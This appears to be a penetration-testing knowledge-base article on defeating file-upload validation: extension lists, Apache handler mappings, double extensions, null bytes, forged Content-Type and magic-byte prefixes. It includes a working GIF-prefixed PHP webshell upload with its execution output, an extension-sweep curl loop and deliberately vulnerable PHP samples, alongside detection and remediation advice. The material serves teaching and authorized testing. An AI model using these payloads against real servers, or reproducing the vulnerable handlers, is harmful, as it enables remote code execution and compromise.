# Upload Filter Bypass

Upload filter bypass is the systematic defeat of the individual validation layers an application places between a POSTed file and the filesystem — extension checks, declared MIME type, and magic-byte inspection — each of which fails to a different, identifiable technique.

---

## Overview

An upload endpoint almost never has "a filter". It has a *stack* of checks, applied in some order, and only one of them is usually the binding constraint. The productive way to test is therefore not to fire a payload list at it, but to determine which layer is actually enforcing and then apply the bypass that matches that layer.

There are five layers in practice, and they fail independently:

| Layer | Where it runs | What it inspects | Bypass class |
| --- | --- | --- | --- |
| Client-side check | Browser JavaScript, `accept=` attribute | Whatever the page decides | Send the request without the browser |
| Extension deny-list | Server, string comparison | The filename you supplied | Case variation, alternate extensions, double extensions |
| Extension allow-list | Server, string comparison | The filename you supplied | Truncation, trailing characters, server-side parsing mismatch |
| `Content-Type` check | Server, request header | A value the client chose | Simply set the header to whatever passes |
| Magic-byte / content check | Server, first bytes of the file | The file's leading bytes | Prefix a valid signature — see [[Polyglot-Files]] |

The layers above the last one all share a single structural defect: **they validate a claim, not the file.** The filename is a claim. The `Content-Type` header is a claim. Only reading the bytes moves past that, and even then, reading only the *first* bytes is a partial read that leaves the rest of the file entirely attacker-controlled.

The final layer — re-encoding the file rather than inspecting it — is the only one that consistently holds, and it is covered under Remediation below.

> [!warning] Authorized testing only
> Every technique on this page writes attacker-chosen content to a server you are testing, and several of them leave executable code behind. Use them only against systems you own or are explicitly authorized in writing to test. Record every artefact you upload and remove it before the engagement closes.

---

## How It Works

### Client-side validation is not validation

An `accept="image/*"` attribute and an `onsubmit` handler that inspects `file.name` exist to give users a good error message. They run on a machine the attacker controls. Every technique below assumes the request is being constructed directly, so this layer never appears again.

```html
<!-- VULNERABLE: advisory only, enforces nothing -->
<input type="file" name="avatar" accept=".jpg,.png"
       onchange="if (!/\.(jpg|png)$/i.test(this.value)) { this.value=''; alert('Images only'); }">
```

### Deny-lists are incomplete by construction

A deny-list must enumerate every dangerous extension. An allow-list must enumerate every safe one. The first list is unbounded and stack-dependent; the second is short and known.

```php
<?php
// VULNERABLE — deny-list, case-sensitive, single extension read.
$bad = ['php', 'asp', 'jsp', 'exe'];
$ext = pathinfo($_FILES['f']['name'], PATHINFO_EXTENSION);
if (in_array($ext, $bad)) {
    die('Blocked');
}
move_uploaded_file($_FILES['f']['tmp_name'], "uploads/" . $_FILES['f']['name']);
```

This loses three ways at once:

- **Case.** `in_array` is case-sensitive, so `shell.PHP` and `shell.pHp` are not in the list. On a case-insensitive filesystem (Windows, macOS default) the stored file is still served as PHP.
- **Alternate extensions.** The list names `php` but not the other extensions the server's handler regex matches.
- **Traversal.** `$_FILES['f']['name']` goes straight into the path, so `../` escapes the directory entirely regardless of extension.

### Which alternate extensions actually execute is a server-config fact

This is where most write-ups go wrong: `.php3`, `.php4`, `.php5`, `.php7`, `.phtml`, `.phar` are *not* universally executable. Whether one runs is decided by the web server's handler mapping, which you can read directly on any box you control. On current Debian/Ubuntu/Kali packaging the mapping is a single anchored regex:

```apache
# /etc/apache2/mods-available/php8.4.conf — verified on Kali, PHP 8.4
<FilesMatch "\.ph(?:ar|p|tml)$">
    SetHandler application/x-httpd-php
</FilesMatch>
<FilesMatch "\.phps$">
    SetHandler application/x-httpd-php-source
    Require all denied
</FilesMatch>
```

Read that carefully, because it tells you exactly what to try and what not to bother with:

- **`.phar` and `.phtml` execute as PHP.** `.phar` is the interesting one — it is rarely on anyone's deny-list, it sounds like an archive rather than a script, and it also carries [[Serialization-and-Templating/Insecure-Deserialization/Insecure-Deserialization|Insecure Deserialization]] risk when touched by a filesystem function.
- **`.php5` and friends do *not* execute** on this packaging. They historically did on RHEL/cPanel-style configurations that used `AddType application/x-httpd-php .php .php5 .php4 .php3 .phtml`, and they still do wherever such a line survives. Test them, but do not assume them.
- The pattern is `$`-anchored, so on Apache a trailing-character trick like `shell.php.` will not match this handler.
- `.phps` is mapped to the source-highlighting handler and denied — a useful source-disclosure primitive when someone re-enables it.

The takeaway is procedural: **enumerate the handler mapping rather than guessing it.** Black-box, that means uploading each candidate extension with a payload that produces an unmistakable response and observing which one executes.

### Double extensions: mod_mime treats every extension as meaningful

Apache's `mod_mime` splits a filename on dots and assigns meaning to *each* recognised component, not only the last one. Its own documentation states the rule and the hazard:

> "If more than one extension is given that maps onto the same type of metadata, then the one to the right will be used, except for languages and content encodings."

and

> "Care should be taken when a file with multiple extensions gets associated with both a media-type and a handler. This will usually result in the request being handled by the module associated with the handler."
> — [Apache HTTP Server, mod_mime: Files with Multiple Extensions](https://httpd.apache.org/docs/2.4/mod/mod_mime.html)

That second sentence is the whole double-extension attack. If a configuration maps `.php` to a *handler* via `AddHandler`/`AddType` while `.jpg` maps only to a *media type*, then `shell.php.jpg` gets its type from `.jpg` and its handler from `.php` — and the handler wins. The file executes.

Apache's documentation gives the fix in the same section: use an anchored `FilesMatch` with `SetHandler` instead of the `Add*` directives, which is exactly what the Debian packaging above does. So the double-extension trick works against `AddHandler`-style configurations and fails against `FilesMatch`-style ones — another reason to identify the configuration rather than spray payloads.

The mirror-image case, `shell.jpg.php`, defeats naive parsing rather than the server: code that reads the extension by taking the substring after the *first* dot sees `jpg.php`, or `jpg` if it also splits again.

```php
<?php
// VULNERABLE — reads the FIRST extension, not the last.
$parts = explode('.', $_FILES['f']['name']);
$ext   = $parts[1] ?? '';           // "jpg" for shell.jpg.php
```

### Null bytes and trailing characters: a parsing/storage mismatch

The idea is that the *validator* and the *filesystem* disagree about where the filename ends. Anything that terminates a C string, or that the target filesystem silently strips, creates that gap.

Modern PHP splits the difference in an instructive way. The validator is still fooled, but the write is not:

```php
<?php
// Tested on PHP 8.4.22
var_dump(pathinfo("shell.php\0.jpg", PATHINFO_EXTENSION));
// string(3) "jpg"     <-- an allow-list check on this PASSES

file_put_contents("/tmp/shell.php\0.jpg", "x");
// ValueError: file_put_contents(): Argument #1 ($filename)
//             must not contain any null bytes
```

So on a current PHP the null byte gets you past the check and then fails loudly at the write. The technique remains live where the check and the write are in different components — a validating proxy or gateway written in one language handing a path to a C-backed API in another, or any legacy stack that predates null-byte hardening. Always try it; just do not be surprised when a modern PHP application throws a 500 rather than storing a shell.

Trailing characters are the same idea without the null byte, and they are a **filesystem** property rather than a language one:

| Suffix | Effect | Where |
| --- | --- | --- |
| `shell.php.` | Trailing dot stripped on write → `shell.php` | Windows / NTFS, so IIS |
| `shell.php ` (space) | Trailing space stripped on write | Windows / NTFS |
| `shell.php::$DATA` | NTFS alternate-data-stream suffix, stripped | Windows / NTFS |
| `shell.php%20` | Only if the server URL-decodes after validating | Any, config-dependent |

None of these do anything on Linux + ext4, where a trailing dot or space is a perfectly ordinary part of the filename. Test them when the stack is Windows; skip them otherwise.

### `Content-Type` forgery

The `Content-Type` header inside a multipart part is written by the client. There is no mechanism by which it could be trustworthy, and yet validating it is common:

```php
<?php
// VULNERABLE — trusts a value the attacker typed.
if ($_FILES['f']['type'] !== 'image/jpeg') {
    die('Images only');
}
```

`$_FILES['f']['type']` is populated directly from the request. Setting it to `image/jpeg` is the entire bypass. The correct server-side equivalent is `finfo`/`mime_content_type`, which derives the type from the bytes — and even that is only as strong as the signature check discussed next.

### Magic-byte checks defeated by prefixing

A magic-byte check reads the first few bytes and compares against a known signature. It is a real improvement over the filename, and it is still a partial read of an attacker-controlled file — nothing constrains what follows the signature.

Verified locally, a seven-byte GIF header followed by PHP satisfies every content-based check PHP offers:

```bash
printf 'GIF89a;' > poly.php.gif
printf '<?php echo "EXEC-OK\\n"; ?>\n' >> poly.php.gif

file poly.php.gif
# poly.php.gif: GIF image data, version 89a, 15419 x 28735

php -r 'echo mime_content_type("poly.php.gif"), "\n";'
# image/gif

php -r 'var_dump(getimagesize("poly.php.gif")["mime"]);'
# string(9) "image/gif"
```

`getimagesize()` is frequently presented as the secure check. It is not: it parses the header and returns dimensions, and here it reports a plausible-looking `15419 x 28735` GIF because the bytes after `GIF89a` were read as the logical screen descriptor. The file is 30 bytes long and is a working PHP script.

The same works starting from a genuine image, which survives stricter parsers because it really is a valid image:

```bash
magick -size 1x1 xc:red real.gif
cat real.gif > app.gif
printf '<?php echo "APPEND-OK\\n"; ?>' >> app.gif

php -r 'var_dump(getimagesize("app.gif")[0], getimagesize("app.gif")[1]);'
# int(1) int(1)          <-- a real 1x1 GIF

cp app.gif app.phtml && php app.phtml | tail -c 20
# ;APPEND-OK
```

This is the boundary between this note and [[Polyglot-Files]], which develops the construction of files that are simultaneously valid in two formats and explains precisely why re-encoding is the control that kills them.

---

## Finding It

Work the layers in order, changing **one variable per request**. Altering the extension, the header, and the leading bytes together tells you nothing about which control exists.

**1. Establish the baseline.** Upload a legitimate file. Record the response, the URL or identifier it is served under, and — critically — whether the stored name matches what you sent. If the server renamed it to a random string, filename-based attacks are already dead and you should move to content and parser attacks.

**2. Probe the extension layer.** Send the same benign image bytes under a series of names and diff the responses:

```bash
for ext in jpg JPG jpeg png gif php pHp phtml phar php5 phps html svg xhtml htaccess; do
  code=$(curl -s -o /dev/null -w '%{http_code}' \
    -F "avatar=@real.gif;filename=probe.$ext;type=image/gif" \
    https://target.example/upload)
  printf '%-10s %s\n' "$ext" "$code"
done
```

An error unique to `php` and `phtml` implies a deny-list; a single error shared by everything except `jpg`/`png`/`gif` implies an allow-list. The distinction determines everything that follows.

**3. Probe the header layer.** Hold the filename constant at an allowed value and vary only `type=`. If `type=application/x-php` is rejected while `type=image/jpeg` is accepted for byte-identical content, the declared MIME type is a control and forging it is the bypass.

**4. Probe the content layer.** Hold the filename and header constant and send bytes that are *not* an image. If that is rejected, the server is reading content; prefix `GIF89a;` and retry. If the prefixed version is accepted, it is a signature check. If it is still rejected, the server is parsing or re-encoding — go to [[Image-and-Document-Parser-Attacks]].

**5. Confirm execution, not just storage.** A 200 on the upload proves nothing. Fetch the stored file and check whether your payload ran or was returned verbatim. A payload returned as text means the directory does not execute scripts, which redirects you to [[Server-Config-File-Upload]] or to reaching the file through [[Local-File-Inclusion-to-Remote-Code-Execution-Techniques]].

For repeated one-variable-at-a-time work against a single endpoint, keeping the multipart body in [[Burp-Repeater]] and editing one field per send is far less error-prone than regenerating `curl` commands. `ffuf` can drive the extension sweep with `-w` over a wordlist and `-mc all` to see every status code, but it is not multipart-native and the request must be supplied as a raw file with `-request`.

---

## Exploitation

A worked sequence against a deny-list that blocks only `php`, on Debian-style Apache packaging where `.phtml` is handled:

```http
POST /upload.php HTTP/1.1
Host: target.example
Content-Type: multipart/form-data; boundary=----b0undary
Content-Length: 236

------b0undary
Content-Disposition: form-data; name="avatar"; filename="avatar.phtml"
Content-Type: image/gif

GIF89a;
<?php echo shell_exec($_GET['c']); ?>
------b0undary--
```

Three bypasses stacked deliberately: `.phtml` is not on the deny-list but *is* matched by the `\.ph(?:ar|p|tml)$` handler; `Content-Type: image/gif` satisfies any header check; and `GIF89a;` satisfies `finfo`, `mime_content_type`, and `getimagesize`. The leading seven bytes are emitted as literal output before the PHP block and are harmless.

```http
GET /uploads/avatar.phtml?c=id HTTP/1.1
Host: target.example
```

```text
GIF89a;uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The `GIF89a;` prefix in the response is the confirmation that the polyglot header survived storage.

Against an **allow-list** of `jpg|png|gif` on an `AddHandler`-style Apache, the double extension is the move instead:

```http
Content-Disposition: form-data; name="avatar"; filename="avatar.php.gif"
```

The check sees `gif` — whether it reads the last extension or, in the buggier variant, splits on the first dot. `mod_mime` sees a media type from `.gif` and a handler from `.php`, and per Apache's own documentation the handler wins.

If the allow-list is enforced correctly *and* the handler mapping is `FilesMatch`-anchored, the filename route is genuinely closed. That is not the end of the test — it is the point at which you pivot to uploading a configuration file that changes how the allowed extensions are interpreted, which is [[Server-Config-File-Upload]].

---

## Impact

| Aspect | Detail |
| --- | --- |
| Remote code execution | The primary outcome when an executable extension reaches an executing directory; typically full compromise of the web tier |
| Stored cross-site scripting | An accepted `.html`, `.xhtml`, or `.svg` served from the application origin executes script with the victim's session — see [[Cross-Site-Scripting(XSS)]] |
| Arbitrary file write | Traversal in the filename overwrites application code, configuration, cron entries, or `authorized_keys` |
| Source disclosure | A `.phps` upload where the source handler is enabled returns highlighted source instead of executing |
| Deserialization | An accepted `.phar` reached by any PHP filesystem function is an object-injection primitive — see [[Serialization-and-Templating/Insecure-Deserialization/Insecure-Deserialization|Insecure Deserialization]] |
| Content-type confusion | A file served with an attacker-influenced type can be interpreted as HTML by a sniffing browser even when the extension is benign |
| Persistence | Uploaded shells survive the session and remain discoverable and reusable by unrelated third parties |

---

## Detection

- **Extension anomalies in the upload path.** The application knows exactly which extensions it generates. Any request for a path under the upload directory ending in anything else — especially `.php`, `.phtml`, `.phar`, `.asp`, `.jsp`, `.html`, `.svg` — is a high-confidence signal, and cheap to alert on at the reverse proxy.
- **The POST-then-GET pattern.** A webshell is planted with a POST and used with a GET to the same directory, usually within seconds and usually from the same source address. Correlating the two is more reliable than matching on payload content.
- **Rapid extension sweeps.** The enumeration in *Finding It* looks distinctive in logs: many uploads in quick succession, identical body size, differing only in the filename, with a mix of success and rejection codes. Rate-limit uploads per session and alert on repeated rejections.
- **Filesystem watch on the upload directory.** With server-generated filenames, the directory should only ever gain names matching that pattern. A file with any other name or extension appearing there is a near-certain compromise indicator; `auditd` or `inotify` on that path is a low-noise control.
- **Mismatch between declared and derived type.** Log both `Content-Type` from the request and the `finfo`-derived type of the stored bytes. Legitimate clients agree; an attacker forging the header does not. Disagreement is an excellent alert with almost no false-positive cost.
- **Response-content tripwire.** Where execution is correctly disabled, an attempt to run an uploaded script yields a download or a 403 rather than a 200 with output. Alert on requests to upload paths that would have been executable had the control been missing.
- **Egress from the web tier.** A shell that works usually calls out. Unexpected outbound connections initiated by the web server process are often the clearer signal, and catch the cases where the upload itself was missed.

---

## Remediation

1. **Allow-list, never deny-list.** Compare a case-normalised extension against a fixed set of permitted values and reject everything else. The deny-list can never be complete because you would have to know every extension every current and future server configuration maps to a handler.
2. **Generate the stored filename server-side.** This is the single highest-value control on this page. A random identifier plus the extension *you* assigned eliminates traversal, overwrite, double extensions, null bytes, and trailing-character tricks in one move — none of them have anything left to manipulate. Never use any part of the client-supplied name in the path; if you must display the original name, store it in the database as data, never as a path component.
3. **Derive the type from the bytes and ignore the claim.** Use `finfo(FILEINFO_MIME_TYPE)` (or the platform equivalent) and map the derived type to your extension, not the reverse. `$_FILES['f']['type']` should never appear in a security decision.
4. **Re-encode rather than inspect.** Decode the image and write a fresh one. A re-encoded file cannot carry appended bytes, EXIF payloads, or format-boundary tricks, because the output is generated by your encoder rather than copied from the input.
5. **Anchor the handler mapping.** Use `FilesMatch` with an anchored regex plus `SetHandler`, as Apache's own documentation recommends and as the Debian packaging does. Avoid `AddHandler`/`AddType` for script types entirely — that is what makes `shell.php.jpg` execute.
6. **Disable execution where uploads land**, at the server level and outside any directory an attacker can write to.
7. **Store outside the web root** and serve through a script that sets `Content-Type` and `Content-Disposition: attachment` explicitly, plus `X-Content-Type-Options: nosniff`.
8. **Serve user content from a separate origin.** This is what turns an accepted `.html` or `.svg` from stored XSS against your users into a harmless file on a domain with no sessions.

A handler that applies points 1–4 together:

```php
<?php
declare(strict_types=1);

// Extension is assigned by us, derived from content — never read from the client.
const ALLOWED = ['image/jpeg' => 'jpg', 'image/png' => 'png', 'image/gif' => 'gif'];
const MAX_BYTES = 2 * 1024 * 1024;

$f = $_FILES['avatar'] ?? null;
if ($f === null || $f['error'] !== UPLOAD_ERR_OK) {
    http_response_code(400);
    exit('Upload failed');
}
if ($f['size'] > MAX_BYTES) {
    http_response_code(413);
    exit('Too large');
}

$mime = (new finfo(FILEINFO_MIME_TYPE))->file($f['tmp_name']);
if (!isset(ALLOWED[$mime])) {
    http_response_code(415);
    exit('Unsupported file type');
}
$ext = ALLOWED[$mime];

// Re-encode with Imagick: output bytes are produced by the encoder, not copied.
$img = new Imagick($f['tmp_name']);
$img->stripImage();                    // drops EXIF, comments, embedded profiles
$img->setImageFormat($ext === 'jpg' ? 'jpeg' : $ext);

// Server-generated name, destination outside the web root.
$name = bin2hex(random_bytes(16)) . '.' . $ext;
$img->writeImage('/var/app/storage/uploads/' . $name);
$img->destroy();

echo $name;   // opaque identifier; the original filename is stored as data only
```

The client's filename is never read, the declared type is never consulted, the bytes are regenerated rather than trusted, and the destination is unreachable by URL. Note that `Imagick` itself is a parser exposed to untrusted input and must be policy-restricted — see [[Image-and-Document-Parser-Attacks]] for the delegate and coder policy that belongs alongside this code.

---

## References

- [OWASP Cheat Sheet Series — File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
- [OWASP — Unrestricted File Upload](https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload)
- [OWASP Web Security Testing Guide — Testing Upload of Unexpected File Types](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/10-Business_Logic_Testing/08-Test_Upload_of_Unexpected_File_Types)
- [Apache HTTP Server — mod_mime, Files with Multiple Extensions](https://httpd.apache.org/docs/2.4/mod/mod_mime.html)
- [PHP Manual — Handling file uploads](https://www.php.net/manual/en/features.file-upload.php)
- [PHP Manual — finfo::file](https://www.php.net/manual/en/finfo.file.php)
- [PortSwigger Web Security Academy — File upload vulnerabilities](https://portswigger.net/web-security/file-upload)

---

## Related

- [[File-Upload-Vulnerabilities]] — the module hub; this note develops the extension, MIME, and magic-byte rows of its attack-surface table.
- [[Polyglot-Files]] — the next step past a magic-byte check: files that are genuinely valid in two formats at once.
- [[Server-Config-File-Upload]] — where to go when the allow-list is correct and the filename route is closed.
- [[Archive-Extraction-Attacks]] — the same trust-the-supplied-name failure, one layer deeper inside an archive.
- [[Image-and-Document-Parser-Attacks]] — what happens when the file passes validation because it really is a valid image.
- [[Null-Byte-Injection]] — the truncation primitive in its general form, shared with file inclusion.
- [[Local-File-Inclusion-to-Remote-Code-Execution-Techniques]] — how to execute an uploaded file when its own directory will not run scripts.
- [[Serialization-and-Templating/Insecure-Deserialization/Insecure-Deserialization|Insecure Deserialization]] — why an accepted `.phar` is dangerous even in a non-executing directory.
- [[Cross-Site-Scripting(XSS)]] — the impact of an accepted `.html`, `.xhtml`, or `.svg` served from the application origin.
- [[Misconfiguration-Vulnerabilities]] — the handler mappings and directory settings that decide whether any of this executes.
- [[PHP-Sink-Taxonomy]] — `move_uploaded_file` and friends as sinks when reviewing this white-box.
- [[Burp-Repeater]] — the practical way to run one-variable-at-a-time multipart tests.
